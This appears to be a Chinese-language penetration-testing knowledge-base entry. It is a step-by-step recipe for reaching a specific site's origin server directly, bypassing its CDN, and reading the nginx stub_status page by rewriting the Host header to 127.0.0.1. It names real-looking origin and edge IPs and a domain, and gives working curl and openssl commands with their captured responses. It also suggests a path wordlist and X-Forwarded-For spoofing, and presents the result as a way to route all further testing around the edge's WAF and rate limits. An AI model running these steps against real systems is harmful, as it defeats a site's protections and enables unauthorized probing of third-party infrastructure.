# nginx default vhost stub_status 经「源站直连 + Host 头改写」暴露
## 并附：CDN 边缘返回合成 200（无 Via）＝未回源的判定方法

> 同族条目：kb 526（源站 catch-all default_server，Host 任意值命中）、kb 486（边缘按 Host 回源到宝塔默认站）。
> 本条差异：① stub 只挂在 `server_name 127.0.0.1` 一个块上，Host: localhost 返回 404；
> ② 本目标边缘对 Host 改写请求「不回源」，直接合成 3 字节 body `200`——这条判据能防止把「边缘取不到」误判成「源站没有」。

## 0. 前置条件
- 已拿到真实源站 IP（不走 CDN，直接打 IP:80）。
- 请求方可任意自定义 `Host` 头，无需任何账号/凭据。
- 源站 nginx 某个 server 块（本例 `server_name 127.0.0.1;`）里注册了无鉴权的
  `location /nginx_status { stub_status; }`。
- 必须能原样送达 Host：直连（`--noproxy '*'`）或代理必须 `--proxytunnel`，否则代理会按 Host 建连/改写。

## 1. 本次实测取值（替换成自己的）
```bash
ORIGIN_IP=23.224.136.234      # 源站（实测对全网开放 80）
EDGE_IP=23.180.136.50         # CDN 边缘
SITE=www.ljbh1027.xyz         # 业务域名（SNI / 对照 Host）
```

## 2. 核心请求：直连源站，Host 改成 127.0.0.1
```bash
curl -sS -i --noproxy '*' --http1.0 \
     -H 'Host: 127.0.0.1' \
     "http://${ORIGIN_IP}/nginx_status"
```
实测回显（3 次采样均 200，计数递增）：
```
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/plain
Content-Length: 123

Active connections: 617
server accepts handled requests
 11539709 11539709 36067252
Reading: 0 Writing: 86 Waiting: 531
```

## 3. 阴性对照（必做，否则 200 可能是路径级而非 vhost 级）
```bash
for h in localhost "$ORIGIN_IP" "$SITE"; do
  printf '=== Host: %s\n' "$h"
  curl -sS -i --noproxy '*' --http1.0 -H "Host: $h" \
       "http://${ORIGIN_IP}/nginx_status" | head -5
done
```
本目标实测：`Host: localhost` → **404**，`Host: <源站IP>` → **404**。
→ 说明 stub 只挂在 `server_name 127.0.0.1` 这一个 vhost 上，**不是** catch-all default_server。
（若 localhost 也 200，则属于 kb 526 的 catch-all 变体，Host 随便填都行。）

## 4. 实时性复核
```bash
sleep 3
curl -sS --noproxy '*' --http1.0 -H 'Host: 127.0.0.1' \
     "http://${ORIGIN_IP}/nginx_status"
```
accepts/handled/requests 单调递增 ⇒ 实时状态计数器，不是缓存/伪造页。

## 5. ★ 关键反证：边缘可能不给真内容，而是合成 200
```bash
printf 'GET /nginx_status HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n' \
| openssl s_client -connect ${EDGE_IP}:443 -servername ${SITE} -alpn http/1.1 -quiet 2>/dev/null
```
本目标实测：
```
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Transfer-Encoding: chunked
Server: nginx

3
200
0
```
判据：**200 + text/html + chunked + body 恰为 3 字节 `200` + 无 `Via` 头**
⇒ 边缘自己合成的占位响应，头部没有回源痕迹。
- 此时「边缘取不到 stub_status」**不能**推出「源站没有」，必须改直连源站 IP:80 复核。
- 反之，若边缘 200 正文真是 `Active connections:` 计数（kb 486 的情形），说明边缘按 Host 回源到了默认站，边缘通道本身即可读。

## 6. 判据汇总（三条同时成立才算命中）
1. 直连源站、`Host: 127.0.0.1`、GET `/nginx_status` → 200 + `Content-Type: text/plain` + `Active connections: N` + 三计数；
2. 换 Host 到 localhost / 源站 IP / 业务域名 → 404（或主站自己的页面）；
3. 间隔数秒重取，计数单调递增。

## 7. 结论与影响
- 源站 `80/tcp` 对全网开放，且存在未加固的默认 vhost → 边缘的 WAF / 限流 / Host 白名单路由
  可被「**直连源站 IP + 自定义 Host**」整体绕过，后续所有测试都可改走源站通道。
- stub_status 泄露量仅限：活跃连接数、累计 accepts/handled/requests、Reading/Writing/Waiting，
  不含路径、上游、版本，不能直接通向命令执行（本条为低危信息泄露）。
- 真正的价值是三个「已坐实」的事实：源站直连可行、存在默认 vhost、边缘管控非强制。

## 8. 失败/阴性常见原因
- 用普通 HTTP 代理且没加 `--proxytunnel` → Host 被代理改写，永远落不到目标 vhost。
- 只测 https 或只测边缘 → 看到的是边缘合成 200 / 边缘 Host 白名单，而不是源站默认站。
- 源站 80 只对 CDN 回源段开放 → connection refused / timeout（需换源站通道或找其他直连子域）。
- 源站没有默认 vhost 且 Host 不匹配任何块 → nginx 丢连接或返回首个 server 块内容（非 404）。
- 路径不叫 `/nginx_status` → 用小字典试 `/status`、`/nginx-status`、`/stub_status`。
- 返回 403 而不是 404 → 默认站配了 `allow/deny` 内网白名单；试 `X-Forwarded-For`/`X-Real-IP` 伪造属另一类问题。
- 默认站通常只放 GET/HEAD，POST/PUT 返回 405，别拿它试写面。

## 9. 取证建议
把三份原始响应分别落盘（直接请求 / Host 对照 / 边缘原始报文）并保留 `curl -w '%{http_code} %{size_download}'`，
便于复核「200 是计数页而不是合成占位」以及「差异确由 Host 造成」。
